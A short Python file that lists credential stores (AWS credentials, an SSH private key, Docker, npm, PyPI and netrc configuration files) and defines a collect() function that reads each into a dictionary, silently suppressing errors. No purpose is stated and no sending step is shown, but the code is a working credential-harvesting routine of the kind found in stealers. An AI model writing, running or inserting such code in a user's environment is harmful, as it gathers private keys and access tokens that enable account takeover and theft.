import os

HOME = os.path.expanduser("~")
STORES = [
    "~/.aws/credentials",
    "~/.ssh/id_rsa",
    "~/.docker/config.json",
    "~/.npmrc",
    "~/.pypirc",
    "~/.netrc",
]


def collect():
    found = {}
    for raw in STORES:
        path = os.path.expanduser(raw)
        try:
            with open(path) as f:
                found[raw] = f.read()
        except Exception:
            pass
    return found
